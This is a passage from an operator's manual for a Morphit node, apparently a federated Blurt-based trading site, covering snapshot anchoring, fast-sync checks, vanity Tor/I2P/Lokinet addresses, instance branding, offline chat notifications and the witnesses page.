login shell, and `-O` because hardened servers turn SFTP off), one shows what
would be sent and sends nothing (`--dry-run`), and the last one asks for the
`@morphit` posting key and anchors it (`--broadcast`). If your server refuses
root logins (the hardening step sets `PermitRootLogin no` once a non-root
login with an SSH key exists), copy the payload in two steps instead. On your
server: `sudo install -m 0644 <payload path> /tmp/`. On your laptop:
`scp -O <your-login>@<server>:/tmp/<payload file name> .` (the payload holds
only public data: the snapshot's CID, hash and block). To read them again later, on your server:
`sudo journalctl -u morphit-snapshot-publish -n 30`. Nothing exists on-chain
until you sign on your laptop, which is why the key never has to live on the
server. Until you do, new nodes fast-sync from the last anchored snapshot, and
the part they must catch up by themselves grows.

The job reads the indexer's own address from `/etc/morphit/indexer.env` to check
it is in sync (`MORPHIT_HEALTH_URL` in `/etc/morphit/snapshot-publish.env`
overrides it). Before v1.20.0 it defaulted to the relay's `:8080` and so never
saw the indexer's sync state.

**Keep the anchoring step manual.** Nodes accept an `indexer_snapshot_v1` op only
when it is signed by `@morphit`'s one posting key — the same key that signs
releases. There is no second or separate key for snapshots: adding another posting
key to the account would make every later release fail verification, and a key
the nodes do not trust makes the snapshot useless for fast-sync. The broadcaster
can read a key from a root-only file (`--broadcast --yes --key-file
/etc/morphit/snapshot-signing.wif`, which the timer would use if that file
existed), but that puts the release-signing key on a server. Do not create that
file. The daily timer exports, pins and prepares the payload; you broadcast it from
your own computer.

**An optional HTTPS mirror.** Setting `MORPHIT_SNAPSHOT_FORGEJO_URL` in the same
file adds a plain-HTTPS download link to the published record. It is a convenience
for a newcomer with no peer list; the CID and your own origins already cover the
federation, so it is safe to leave unset.

### Rehearsing fast-sync without touching anything

```
sudo morphit-ops fast-sync --rehearse
```

Finds the newest anchored snapshot, downloads it over whichever transport this
node uses, verifies it against the on-chain fingerprint, and stops. Nothing is
written; your database and running indexer are untouched, so it is safe on a
production box. On a hidden-only node it will refuse clearnet sources outright
rather than quietly using one.

### Measuring where a slow initial sync spends its time

On the node, from the install directory:

```
cd /opt/morphit
set -a; . /etc/morphit/indexer.env; set +a
node_modules/.bin/tsx --tsconfig tsconfig.smoke.json apps/indexer/scripts/sync-profile.ts --windows 12
```

It fetches a few sample windows of old blocks through the indexer's own RPC pool,
routed exactly as the service routes it, and reports whether the sync is limited
by fetching (the RPC pool, Tor or I2P latency) or by applying blocks. It is
read-only and safe while the indexer runs; `--with-db` also measures the
per-window database commit using a temporary table it drops on exit.

### If an upgrade reports an address mismatch

Your privacy-network router publishes what it is really hosting, and the upgrade
compares that against what you advertise. If they differ, peers cannot reach you
on the address they were given. Change the setting the message names in
`/opt/morphit/morphit.config.env`, then re-publish so the federation learns it:

```
sudo morphit-ops        # → "Re-publish my registration on-chain"
```

Restart the indexer first if you edited the file while it was running, so the new
value is the one that gets published.

### Adding a vanity `.loki` or `.i2p` address

**Your server must hold the private key.** There is no way around it: the daemon
proves ownership of the address on every connection. Import it so it is not
sitting in plaintext:

```
sudo morphit-ops import-altnet-key --network=lokinet --in=/path/to/seed.private
sudo morphit-ops import-altnet-key --network=i2p     --in=/path/to/eep.dat
```

It is encrypted with your passphrase into the keystore. Your original file is
deliberately NOT deleted — move that copy offline.

**The two are not equivalent, and the difference matters.**

A `.loki` name is an ONS record on the Oxen chain. Once it confirms, every
Lokinet user resolves it. It is genuinely global.

A `.i2p` name is **not** cryptographic. The real address is always the
`.b32.i2p`; `morphit.i2p` is an address-book entry pointing at it. It resolves
only for users whose router subscribes to a registry that carries the entry — so
it will work for some people immediately, for others later, and for some never.
That is an I2P property, not something Morphit can change. Keep publishing the
`.b32.i2p` as the address of record; treat the name as a convenience.

**The frontend needs no change.** It listens with `server_name _` (a catch-all)
and alt-network traffic reaches it directly, bypassing the web firewall — which
is why an `.onion` works while clearnet goes through the WAF. No `SERVER_NAME`
edit, no certificate, nothing.

**You edit the daemon config by hand, on purpose.** Morphit will not rewrite
`lokinet.ini` or the i2pd tunnel config for you: a bad tunnel edit takes the site
off the network, and that is not a risk worth automating. For Lokinet, add the
SNApp service (with a `keyfile=` line so the address stays stable), then restart
Lokinet. For I2P on a server the installer set up, add no tunnel: the
`[morphit-web]` tunnel already exists, and a vanity `.b32.i2p` key replaces its
key file, `/var/lib/i2pd/morphit-web.dat` (§23, "Putting a vanity Tor or I2P key
in place"; `sudo morphit-ops alt-address` prints the commands).

**Then record the addresses and re-publish**, or peers never learn them:

```
sudo morphit-ops        # → "Set up a Tor / Lokinet / I2P address"
sudo morphit-ops        # → "Re-publish my registration on-chain"
```

**Finally, confirm the router really hosts what you advertise.** The next upgrade
compares your config against what Tor and i2pd actually serve and prints a
`CONFIG/ROUTER MISMATCH` if they differ. One instance advertised a `.b32.i2p` its
own router had stopped hosting — every peer's fetch failed, for an unknown
period, hidden by its other address still working. Do not skip this check.

---

## 53. Per-instance branding — your logo, icons and site name

Every instance serves the same signed frontend, but it can carry the operator's
own logo, icons, site name and (since v1.20.0) colours, without a rebuild and without tripping visitors'
build-integrity check. The full guide is [`BRANDING.md`](BRANDING.md); this is the
operator summary.

**Set it up once:**

```sh
sudo morphit-ops branding apply \
  --logo /home/you/my-logo.svg --logo-footer /home/you/my-wordmark.svg \
  --icon /home/you/my-symbol.svg --name "Vigilante Trading"
```

Full paths always work; a plain file name is looked up in the folder you ran the
command from. The files are validated (an allowlist of plain-drawing SVG parts;
scripts, links and external references are refused) and copied to
`/etc/morphit/branding/`; the name is written, quoted, to the install's
`morphit.config.env` as `MORPHIT_INSTANCE_BRAND_NAME` (backed up first). The
branding folder is outside the install and upgrades carry `morphit.config.env`
forward, so every `morphit-ops upgrade` re-applies them. `--short-name` sets the
Android home-screen label (iPhones use the name). `--name=` or `--name Morphit`
removes the name. (The red BETA marker and `--beta` were removed in v1.21.5.)
**Colours (v1.20.0):** `--theme-from '#f3dca0' --theme-to '#bb872f'` (optional
`--theme-mid`, `--theme-background`, `--theme-button bright|deep`), or a preset
`--theme champagne-gold`; `--theme morphit` goes back. Keep the quotes (an unquoted
`#` starts a shell comment). Unreadable colours are refused before anything is
saved; the values go into `morphit.config.env` as `MORPHIT_INSTANCE_THEME*`. See
[BRANDING.md "Colours"](BRANDING.md#colours).
Restart the indexer (`sudo systemctl restart morphit-indexer`) for RSS feed titles
to pick up a new name.

**Check, change, undo:**

| Command | What it does |
|---|---|
| `sudo morphit-ops branding status` | What is configured, and whether the build directory matches it |
| `sudo morphit-ops branding setup` | Guided: asks for each file, the name and the colours, then applies (the menu's *Branding* item) |
| `sudo morphit-ops branding apply` | Apply again (after editing the files or the config by hand) |
| `sudo morphit-ops branding apply --dry-run` | Show what would change |
| `sudo morphit-ops branding reset` | Serve the plain Morphit look again (config kept) |

**What changes on disk.** Only files outside the on-chain release manifest:
the two logo SVGs under `/brand/`, the site's `brand/brand.json` and `brand/theme.css`
(the name and colours every page loads before it paints), `/favicon.svg`,
`/app-icon.svg`, `/app-icon-maskable.svg`, the PNG app icons, iPhone/iPad launch
screens under `/splash/`, `/manifest.webmanifest`, any images the operator puts
under `/etc/morphit/branding/static/` (images only — pages, scripts, fonts and the
warrant canary files are refused), and the site-name slots in the prerendered
pages (recorded at build time in `.brand-slots.json`, in the build directory).
`index.html`, the service worker and `_app/` are never written. `verify.json` gets
fresh hashes and an `operator_branding` block listing the re-branded files, which
*About this instance* shows. The canonical originals are saved to
`apps/web/.brand-pristine` before anything changes, which makes `reset` exact and
lets an interrupted `apply` be finished or undone by the next run.

**Icons and launch screens** are rasterized from your SVGs by `rsvg-convert`
(`librsvg2-bin`) or ImageMagick. Neither is part of a Morphit install; when both
are missing, `branding apply` offers to install `librsvg2-bin` (not on a node that
reaches the network only over hidden services, where `apt` would go out over the
clearnet — install it your usual way there; the appliance bundle built with
`scripts/build-offline-bundle.sh` carries it, the release's offline bundle does not), and
the upgrade prints the same warning. Without one, those images keep the Morphit mark — or put
your own PNGs in `/etc/morphit/branding/` (launch screens under `static/splash/`).

**Bare-metal web root.** When the frontend is served from a copied web root
(`MORPHIT_WEB_ROOT`, default `/var/www/morphit-frontend`), `branding apply` copies the
changed files there too. A container frontend bind-mounts the build, so it is
live at once.

---

## 54. Offline notifications — the accounts your users' notes come from

**What your users get.** In *Settings → Offline Notifications* a user can give
one or more of her own addresses — Matrix, Session, XMPP, Telegram, email — and
confirm each with a code sent to it (for Telegram the other way round: she
sends the bot a code). Since v1.24.12 two more need nothing from you:
**SimpleX** (your site's own SimpleX bot, which every upgrade installs and
keeps running, §54.5) and **her own Blurt account** (a 0.001 BLURT transfer
from your relay's account with the note as its memo, §54.6). When someone sends her a chat message
while she is away, your site sends her a short note there, in her language:

> Someone just sent you a chat message on Vigilante Trading. Open it here to read it and reply: https://vigilante.trading/es/chat?n=…

It names your site (your brand name, else your instance name), never who wrote
or what they wrote. The link opens that conversation — scoped to its order
when the thread is about one — and works only for her account (opening it asks
your relay, signed with her key; a forwarded link opens nothing). The link
uses the address she set her notes up from — your `.onion`, `.i2p` or `.loki`
address if she was on one of them, else your clearnet address. Links expire
after 7 days.

**When a note is sent.** A random 10 to 60 minutes after the message, and
always on a quarter hour (:00, :15, :30, :45 UTC) — the same moments for
every user and every message. The app that carries the note (her mail
provider, Telegram, a Matrix or XMPP server) sees when it arrives, and chat
messages are public on the chain; this way the note's time does not point at
one message. The card tells her that app can read her notes and see when
they arrive. A note
goes only if she still has not seen the message: none while she has your
site open (her browser tells the relay once a minute; kept in the relay's
memory for three minutes, never written down), none once she has replied or
read the thread. One note per thread until she has read it or replied,
however many messages; someone she has never written to earns her at most
one note a day; at most 20 notes a day per user. A message older than 30
minutes never gets one (a node catching up after an outage stays quiet), nor
one from someone she has blocked since. A
failed send is retried twice, each on the next quarter hour at least five
minutes later; a note that reached none of her apps does not count as one
she was given.

**Review reminders (v1.24.14).** The same apps also get a short reminder when
a trade is done and she has not rated the other trader:

> Your trade on Vigilante Trading is done. Rate the other trader here, it takes a second: https://vigilante.trading/es/chat?n=…

It names nobody, on a shared quarter hour like every note, and its link opens
that conversation with the rating card. A quarter of an hour or more after the
trade was done, once more the next day, never a third time; one trade at a
time, two hours apart at least; none while she has
your site open, once she has sent a review, or about someone either of them
blocked. It counts toward the 20 notes a day. Your indexer works out from the
chain which trades are done (the order completed naming the other, the BLURT
paid, or a review by the other side) and looks only at accounts that turned
notifications on at your site. People with phone or browser notifications get
the same reminder there (§42); *Settings → Notifications → Feedback* turns it
off.

**She can only choose the apps you set up here.** With none set up (and no
addresses still saved from before), the card is not shown at all.

### 54.1 Set it up

```sh
sudo morphit-ops offline-notify          # guided; also in the sudo morphit-ops menu
sudo morphit-ops offline-notify status   # what is on, nothing changed
```

For each app it asks for the account your site sends from, **tests it** — a
real note to an address you type (yours; it is not saved), or for Telegram the
token checked with Telegram — saves it, restarts the relay and asks the running
relay whether the app is now offered. For email the test note is always sent.
For Matrix the wizard signs in to the account for real, and the test note is
optional. For Session the test note is optional; without one only the settings
are checked, and the wizard says the account was not tested. For XMPP the test
note is needed, except for an account the wizard has just made for you: that one
it offers to save without a test note (only its settings are checked then). The default
answer is Yes when the wizard also made its password, because that password is
kept nowhere else and not saving would lose the account; it is No when you typed
the password yourself.
A failed test saves nothing unless you say so. Use accounts made for this, never
your personal ones:

| App | What you need | Notes |
| --- | --- | --- |
| Matrix | an account that **already exists** on any homeserver (username + password, or an access token): the wizard signs in to it, it does not make one. On matrix.org, make it at https://app.element.io → *Create account*: it asks for an email address, emails a code to type in, and wants a password of at least 10 characters. Not with *Continue with Google/Apple/GitHub* — that account has no password to type in the wizard. | The bot keeps **one chat per address**: the first message to someone (your test note, or a user's code) comes with an invitation, and every later message to that address — codes, notes, your next test note — comes in that same chat. The bot never leaves it because a message was sent; it leaves only when nothing may use it any more (below). If she leaves the chat herself, the next note invites her back to the same chat. A new chat is opened only when the bot can no longer write to her in her chat: it is no longer in it, or she cannot be invited back (her homeserver refuses, or she is banned from it), or someone else is in a chat an older version opened (below). A homeserver that is slow, down, rate-limiting the bot or refusing it everything (a suspended bot account) never makes a new chat: the note is tried again later. Which chat belongs to which address is kept in the relay's database (a keyed hash of the address → the room, sealed; one row per address, whichever accounts saved it), so the bot finds it again after a restart, and two notes sent at once — even by two relay processes — end up in one chat (the second leaves the chat it had just opened). The chats are private: only the bot can invite anyone into them, and someone invited later would not see what was written before. Chats opened by v1.21.18 or older let her invite others too, and show them the past messages; such a chat is used only while nobody but her and the bot is in it, and is replaced by a new one otherwise. The bot keeps no list of its own chats on its homeserver (no `m.direct`): her Matrix app shows the chat as a direct chat from the invitation. A refused sign-in shows what the homeserver answered (wrong username or password, no such account yet, too many attempts, no password sign-in); for an address whose own `/.well-known` names another (matrix.org → matrix-client.matrix.org) the wizard signs in, and saves, that one. Its token does not expire (no refresh token is asked for). A homeserver that answers the sign-in with a redirect is refused: the password is never sent on. A test note to an address with no chat yet comes with an invitation: accept it to read the note; the bot stays in that chat. The address of your latest test note is kept (sealed, like users' addresses), so its chat stays — whatever users do with that address — until you turn Matrix off; a test note to another address lets the older chat go. When the relay's saved addresses cannot be opened (its key is missing, or the database does not answer) no test note is sent, so no chat is opened that nothing would keep; the wizard says so. A homeserver too slow for the test note (the wizard waits about two and a half minutes) is said plainly. An `http://` homeserver address is accepted only for a homeserver on this server or an `.onion` address (the bot's password and token never cross the internet unencrypted). |
| Session | nothing — the wizard makes a new Session account for your site (or takes the 13 recovery words of one you have) | Sent through Tor, which a standard install runs (on by default; the relay reaches it at `MORPHIT_RELAY_TOR_SOCKS`). Users find the first note under *Message Requests*. The account's display name is your site's name. |
| XMPP | nothing — the wizard can **make the account** on a free public server (no email address needed), or take one you have (address + password) | *Make a new one*: it asks og.im, openim.nl and jabber.de (or a server you name) live whether they take new accounts, and offers only those that do. It checks the username (2–32 of a–z, 0–9, `.` `_` `-`) and the password (12–128 characters, not containing the username, three kinds of characters or 20+ characters, plain characters — no space at either end, no quotes around it, no special or invisible spaces — typed twice) before anything is sent — or makes a strong 24-character one if you press Enter (kept only in the settings file). A server that wants a picture check shows a web page; you type what it shows, within about half a minute (the server stops waiting then; the next try brings a new picture). A refusal shows the server's own reason (name taken, password too weak, too many new accounts lately). Then it turns the account's message archive off, sends a test note and saves; with no test address it offers to save the new account untested. A new account you choose not to save stays on its server, and the wizard says so (a name taken from then on; a password made for you is kept nowhere). The server's address comes from the domain's DNS records (`_xmpp-client._tcp`, else `_xmpps-client._tcp`); on a zero-clearnet site only an `.onion` server, and no DNS is asked. STARTTLS or direct TLS; it never logs in, or registers, without encryption. |
| Telegram | a bot: in Telegram open **@BotFather**, send `/newbot`, copy the token | Users link their Telegram by sending the bot a code (the card has a button for it). Telegram sees which users the bot writes to and when, and can read the note (it names your site and carries the link). |
| Email | a mailbox made for this site at a mail provider that lets programs send mail (SMTP): its outgoing server, port (587 STARTTLS or 465 TLS), login (usually the mailbox's address) and password (often an app password) | Nothing extra runs on your server: notes go out through that mailbox, as a mail app would send them. Send **from an address at that provider**. If you published the "this domain sends no email" DNS records ([RUN-A-MORPHIT-NODE.md §13](RUN-A-MORPHIT-NODE.md)), mail from your site's own domain is refused unless you change them first. |

**Tor-only (zero-clearnet) sites.** Only servers at an `.onion` address work
(Matrix, XMPP, email); Telegram and Session cannot be offered; the link in a
note is your `.onion` address. The relay refuses a clearnet server before it
connects, and the wizard says so. An `.onion` server needs no certificate
from a public authority (none issues them for `.onion` names): its address is
its key, so Tor proves who answers and encrypts the connection end to end.
The relay therefore does not check the certificate of an `.onion` mail or
XMPP server, and a mail server there without STARTTLS is accepted. A
clearnet server's certificate is always checked.

### 54.2 Where everything is kept

- **Your accounts' settings:** `/etc/morphit/relay-notify.env`,
  `root:morphit-relay 0640` — the relay reads it, the indexer cannot. It holds
  passwords, tokens and the Session recovery words, so it is not in the shared
  service group, and the relay's pre-start helper puts it back if anything
  widens it. The relay unit sources it with bash; the wizard writes every
  value single-quoted, so a password with a space, a `$` or a quote is safe. To
  edit it by hand keep that form (`KEY='value'`, a `'` written as `'\''`), then
  `sudo systemctl restart morphit-relay`. The wizard changes only the lines
  of the settings it changes: your comments, and any line it cannot read the
  way bash would, are kept as they are. The keys:
  - Matrix: `MORPHIT_NOTIFY_MATRIX_HOMESERVER`, `MORPHIT_NOTIFY_MATRIX_TOKEN`, `MORPHIT_NOTIFY_MATRIX_USER_ID`
  - Session: `MORPHIT_NOTIFY_SESSION_MNEMONIC`
  - XMPP: `MORPHIT_NOTIFY_XMPP_JID`, `MORPHIT_NOTIFY_XMPP_PASSWORD`, `MORPHIT_NOTIFY_XMPP_HOST`, `MORPHIT_NOTIFY_XMPP_PORT`, `MORPHIT_NOTIFY_XMPP_SECURITY`
  - Telegram: `MORPHIT_NOTIFY_TELEGRAM_TOKEN`, `MORPHIT_NOTIFY_TELEGRAM_USERNAME`
  - Email: `MORPHIT_NOTIFY_EMAIL_HOST`, `MORPHIT_NOTIFY_EMAIL_PORT`, `MORPHIT_NOTIFY_EMAIL_SECURITY`, `MORPHIT_NOTIFY_EMAIL_USER`, `MORPHIT_NOTIFY_EMAIL_PASSWORD`, `MORPHIT_NOTIFY_EMAIL_FROM`
- **Your users' addresses:** in the database (`offline_notify_channels`), each
  sealed with AES-256-GCM under a key that is **not** in the database:
  `/var/lib/morphit-relay/offline-notify.key` (the relay's own 0700 state
  directory, made on first use). The database alone — a stolen dump, a copy on
  another box — opens none of them. A relay that finds its key missing or
  replaced never makes a new one over the saved addresses: offline notices
  stay off (`offline_notify_unavailable` in its log) until the key file is
  back (the relay tries again by itself — after 5 s, 10 s, 20 s … then every
  5 minutes — and logs `offline_notify_on` once they are on), or you choose *Start over* in `sudo morphit-ops offline-notify`, which
  deletes every user's saved addresses, waiting notes and links, and the key
  file, then restarts the relay (it makes the new key as it starts) and
  checks that it did. Start over is offered only when the key file is gone
  or is another key — not when it merely cannot be read (for example after
  the relay moved to another user) or the database does not answer; the
  wizard then says what to check, and the addresses are kept. Lookups use keyed hashes
  of the address, never the address. Nothing ever sends an address back to a
  browser — not even to her: once saved, the card shows only "On".
- **Backups and snapshots leave all eight tables' rows out**
  (`offline_notify_channels`, `_code_log`, `_address_log`, `_pending`,
  `_links`, `_leave`, `_key`, `_matrix_rooms`): after a restore or a
  reinstall users set their addresses up again. Moving to a new server is the
  same. The Matrix bot is then still in the chats it had, but nothing on the
  new database names them: a user who sets the same address up again gets a
  new chat, and the old ones stay with the bot. To drop them, sign in to the
  bot's account in a Matrix app and leave them, or set up a new bot account.
- **Right after an upgrade** the relay may start before the indexer has
  updated the database for this version: offline notices are then off for a
  moment (`offline_notify_unavailable`, "tries again by itself") and come on
  without a restart once it has (`offline_notify_on`).
- **Which Matrix chat is whose:** `offline_notify_matrix_rooms`, one row per
  address — a keyed hash of the address (not the one the code limits use, so
  the two cannot be matched) and its room, sealed like the addresses. No
  account is in it. The row goes once the bot has left the chat (or its
  leave is given up after about two days: the bot is then still in it). Upgrading
  from v1.21.18, where each saved address kept its own room, keeps for each
  address its newest chat and has the bot leave the others.
- **The accounts your notes come from** must not keep a list either. The
  wizard reminds you to turn off the mail provider's copy of every sent mail
  ("Sent"), and turns the XMPP account's message archive (MAM) off itself
  (it says so when the server has no such setting) — either would list your
  users' addresses. The Matrix bot leaves and forgets a chat once nothing
  may use it any more — no saved address of any account (a user's, waiting
  for its code, confirmed or kept aside while she confirms a new one, or your
  latest test address) is the address of that chat:
  when she removes or changes her address, when a code is never
  confirmed (it expires, or is guessed wrong five times), when its first
  message fails, when you turn Matrix off. It never leaves a chat because a
  note was sent, and a chat two accounts share (both gave the same address)
  stays while either of them keeps it. The relay queues each
  such room (`offline_notify_leave`, in the same database transaction as
  whatever stopped holding it), and works through the queue, trying again for about two
  days when your homeserver does not answer — one chat at a time, and never
  holding the database while the homeserver answers. Just before leaving it
  checks again, so a chat whose address was set up again meanwhile is kept.
  If her address is set up again while the bot is leaving: when the leave
  fails and nothing was sent to her meanwhile, she keeps her chat; otherwise
  her code or note comes in a new chat (and the old one is left). If
  Matrix's settings are taken out of the settings file by hand, the bot cannot
  sign in to leave: the queue waits until Matrix is set up again (or leave
  the chats in a Matrix app). Use *Turn an app off* instead. Session keeps no
  copy of what it sends (the copy Session apps normally sync to their own
  account is not made).
- **What the apps in between see.** Apart from Session (end-to-end
  encrypted), a note is readable by the servers that carry it: your mail
  provider and hers, the bot's homeserver and hers (the bot's chats are not
  encrypted), the XMPP servers, Telegram. They learn that she uses your site,
  when a note arrived and its link — never who wrote or what. To deliver
  anything at all, her address goes to the provider of the account your notes
  come from. The FAQ tells users the same.
- **Logs** never contain an address, a code or a link: the relay logs which app
  and what kind of error, nothing else, and its access log does not read the
  answers to these requests at all (the answer to "Connect Telegram" carries
  the code she is about to send the bot). BunkerWeb's ModSecurity rule for
  the relay's paths turns ModSecurity's rules off for them and, belt and
  braces, also turns its audit log and request-body reading off explicitly,
  so the WAF does not record what she typed whatever ModSecurity version
  BunkerWeb runs (`sudo morphit-ops upgrade` brings the older rule up to this
  one; on libmodsecurity 3.0.12 the older rule already kept these requests
  out of the audit log).
- **Requests are bound to her key and to your site.** Each change she makes
  is signed with her Blurt posting key — as two of your RPC nodes agree it
  is, when you have more than one — for your relay only (a signature for another site's relay
  does nothing here), and each signature works once, within five minutes.
  A user can ask for at most 6 codes a day, at most 3 of them for one
  address, and one address gets at most 5 a day whoever asks (counted per UTC
  day; `+tags` and Gmail dots count as the same address), so your accounts
  cannot be turned into a spam cannon. Past those 5 the card still says the
  code was sent (nothing is), and every "send me a code" is answered eight
  seconds after it arrived whatever happened (a send still running finishes
  in the background): neither the answer nor its timing tells anyone
  whether someone else used that address today. The posting key must sign
  for her on its own (a key that is only one of several required ones is
  refused). Per IP, only failed requests that cost the relay a chain lookup
  or a signature check count (one IP may be every Tor visitor). Once an IP
  has used those up, a request from it is still checked if the user's key
  was seen on the chain within a day — within a small shared budget per
  second, so a flood cannot make the relay work without limit (during one,
  a user may have to try again a moment later). Per account, taking an
  address back (delete, cancel) has a generous limit of its own, and a
  refused request takes no room in the memory of used signatures.

### 54.3 Turning an app off, and users' own controls

`sudo morphit-ops offline-notify` → *Turn an app off* first deletes every
address users saved for that app (the Matrix bot also leaves their chats, and the chat of your own test note),
then deletes that account's settings and restarts the relay. Users who chose
it stop getting notes there; their other apps keep working. If you turn the
app back on, they set that address up again. For Matrix, if the bot cannot
leave every chat within about a minute and a half (your homeserver does not
answer, or is slow), the wizard says how many are left and keeps Matrix set
up, so the relay goes on trying; run *Turn an app off* again later. If it
stops after the addresses were deleted, it never says "Nothing was changed":
it says how many are deleted already, and that the app stays set up until
you run *Turn an app off* again. (If an app's settings go away
any other way — the file edited by hand — users who had it see it on the card
as no longer offered, with a button to delete what they saved.) A user can delete every address she
gave your site at any time (*Delete all my addresses*), which also drops her
waiting notes and links. When she changes an address, the one she had is
kept (still sealed, and still getting her notes) until she confirms the new
one: if she cancels, or the
new code cannot be sent, expires or is guessed wrong five times, her old
address comes back, so a change never leaves her without notes.

### 54.4 When something is not working

- `sudo morphit-ops offline-notify status` — each app's state, and why one with
  settings is off (incomplete settings, a clearnet server on a Tor-only site,
  no Tor for Session), and whether the saved addresses can be opened (the
  key file is fine, missing, another key, or cannot be read; or the database
  did not answer).
- `sudo morphit-ops offline-notify` → *Send a test note* — through the relay's
  own code and network rules; on failure it shows the stage and the server's
  code (for example `SmtpError: mail server refused at AUTH (535)`).
- `journalctl -u morphit-relay | grep -E 'offline_notify|notice_'` —
  `offline_notify_code_failed` (a code could not be sent: the user sees "could
  not be sent right now"), `notice_channel_failed` (one app failed for one
  note; the others still went), `notice_failed`. Each names the app and the
  error kind only.
- A user whose code "could not be sent" usually typed an address that does not
  exist, or (Matrix) one whose homeserver refuses invitations from yours.
- "Too many codes today": the limits above; they reset at midnight UTC.
- A Telegram chat that sends the bot five wrong codes is ignored for a day
  (a relay restart forgets this); the bot never answers a wrong code.

### 54.5 SimpleX (v1.24.12) — your site's own SimpleX bot

SimpleX Chat has no phone numbers and no user names. Your site runs its own
SimpleX bot: SimpleX's command-line program (`simplex-chat`, its release
pinned by SHA-256) as the service `morphit-simplex`, under its own user, with
its profile in `/var/lib/morphit-simplex` (0700). **There is nothing to set
up**: `sudo morphit-ops upgrade` (and a fresh install, at its end) installs it
— from the offline bundle when the upgrade brought one, else from SimpleX's
GitHub release, directly or through Tor (a zero-clearnet site: through Tor
only) — makes its settings (`/etc/morphit/simplex.env`: its local port, your
Tor's SOCKS address, and its name, your site's name with `_notes`), starts it
and waits for it to answer, and only then tells the relay
(`MORPHIT_NOTIFY_SIMPLEX_PORT` in `/etc/morphit/relay-notify.env`) and restarts
it. A new program the bot does not answer on is replaced by the previous one;
a bot that still does not answer is stopped and SimpleX is not offered (the
other apps are unaffected), and the next upgrade tries again.

- **Network.** The bot's WebSocket listens on `127.0.0.1` only (the relay talks
  to it there; it has no password, so it must never be reachable from outside
  this server). Everything the bot sends goes through your Tor
  (`--socks-proxy`): SimpleX's servers never see your server's address.
- **How a user links it.** The card shows the bot's SimpleX address (a link, a
  QR code to scan with the phone, and a copy button) and a code; she connects
  to the bot in SimpleX Chat and sends it the code. The bot accepts every
  contact request by itself; the relay keeps the contact's number, sealed, as
  her address, and reads nothing else she sends. A contact that sends five
  wrong codes is ignored for a day, as on Telegram.
- **What SimpleX sees.** Notes are end-to-end encrypted, as all SimpleX
  messages: the SimpleX servers that carry them see neither your site nor her.
- **The wizard.** `sudo morphit-ops offline-notify` → *Set up SimpleX* runs the
  same setup the upgrade does, right now, and shows the bot's SimpleX address.
  Once it is on, *Change SimpleX* offers: keep it; **make a new SimpleX bot**
  (a new identity and address: the old profile and every SimpleX link users
  saved are deleted, and they link SimpleX again); or **turn SimpleX off**
  (users' SimpleX links are deleted, `MORPHIT_NOTIFY_SIMPLEX=off` is written and
  the bot stopped; its profile is kept).
- **Its state.** `sudo systemctl status morphit-simplex`,
  `sudo journalctl -u morphit-simplex -n 50 --no-pager`;
  `sudo morphit-ops offline-notify status` shows whether the relay offers it.
  The profile folder holds the bot's SimpleX identity and its contacts: keep
  it, or users must link SimpleX again.
- **Not wanted.** The wizard's *Turn SimpleX off*, or by hand: add
  `MORPHIT_NOTIFY_SIMPLEX=off` to `/etc/morphit/relay-notify.env`, then
  `sudo morphit-ops upgrade --heals`: the
  bot is stopped and turned off, the relay no longer offers it, and its folder
  is kept (turning it on again keeps the same SimpleX address). Only x64
  servers can offer it (SimpleX publishes its program for x64 only).

### 54.6 Blurt notes (v1.24.12) — to the user's own Blurt account

A user who spends time on blurt.blog can have her notes sent to her Blurt
account too. Each note is a **transfer of 0.001 BLURT from your relay's account
to hers, with the note as its memo**: blurt.blog and the Blurt wallets show an
incoming transfer and its memo. Her account is the address (the request is
signed with her key), so there is no code. In the card it is a checkbox, **on
by default once she has turned on any other app**; she can untick it, and that
choice is kept. She can also turn Blurt notes on alone.

- **Your relay pays** for each note: the 0.001 BLURT and the network fee (the
  flat fee per operation and the fee per kilobyte; the explorer page shows the
  current ones). At most `MORPHIT_NOTIFY_BLURT_DAILY_MAX` notes a day are sent
  this way, for all users together (default 200); past it, a note still reaches
  a user's other apps. Keep the relay's account funded (§47).
- **Public on the chain.** Anyone can see that your relay's account sent her
  account a note, and when — never who wrote to her or what they said (the memo
  is the same short note every app gets). The card says so.
- **Signed with the relay's active key**, never while the relay refuses to sign
  (its key no longer matches the chain's, or the kill-switch is on); then the
  note goes to her other apps only.
- **Not wanted.** `MORPHIT_NOTIFY_BLURT=off` (or
  `MORPHIT_NOTIFY_BLURT_DAILY_MAX=0`) in `/etc/morphit/relay-notify.env`, then
  `sudo systemctl restart morphit-relay`. Users who had it see it as no longer
  offered.

---

## 55. The Blurt Nodes page (/witnesses) — what your instance does for it

Since v1.23.0 every instance has a **Blurt Nodes** page (`/witnesses`, linked at the
bottom of the footer's Federation list): every Blurt witness, ordered by stars — how
long it has produced blocks (full marks after two years since v1.23.2), how few it has
missed (since v1.23.2 the last day's misses count extra, so a witness starting to miss
loses stars the same day) and whether its version is current — with vote buttons for signed-in users (a witness vote is signed with the user's
Active key in their browser, like Power Up; your indexer relays it, `/v1/broadcast`).
Nothing to set up. What it costs your server:

- **Chain reads.** The list (`get_witnesses_by_vote`, about 200 KB) at most once a
  minute while people look at the page, and once every 10 minutes whatever happens, to
  write down each producing witness's total of missed blocks (the page's "missed in
  24 h" flag, which since v1.23.2 also lowers the stars; the chain keeps only the running
  total). Each instance counts these from its own samples, so two instances can show a
  witness a third of a star apart for a while. On a clearnet instance, also the
  producing witnesses' accounts (one read of about 80 KB) at most once an hour, for their
  picture addresses.
- **A small local table**, `witness_missed_samples` (schema v72): about 30 rows every
  10 minutes, kept 26 hours. Never in a snapshot.
- **The witnesses' pictures**, only on a clearnet instance and only after a visitor
  clicks "display": your indexer fetches each producing witness's picture from the host
  the witness chose, at most once a day per picture (a failed one is tried again after an
  hour), and serves it from your own address — the browser
  still contacts nothing but your site. Each fetch goes through the same guarded
  fetch as the federation probe (https only, every DNS answer checked public and the
  connection pinned to it, no redirects, at most 1 MiB and 4096 px a side, and only a
  PNG, JPEG, GIF or WebP is kept; its DNS lookup has its own timeout and does not use
  the system resolver's shared threads). If the witness's own host fails (gone from DNS,
  down, or not an image), v1.23.2 asks the Blurt image proxy instead,
  `https://imgp.blurt.blog/profileimage/<witness>/64x64`, through the same guarded fetch
  (it may redirect at most three times, only within `imgp.blurt.blog`, all within the one
  10-second timeout) — but only for a
  witness that set a picture; the log then says `avatar_via_proxy`. The picture host sees your server's address and
  `User-Agent: morphit-indexer/account-picture` (`…/witness-avatar` before v1.23.3,
  which shares this fetch with every page's pictures: §57). If you firewall the indexer's outbound
  traffic, pictures simply stay the plain head. A zero-clearnet (Tor/I2P-only)
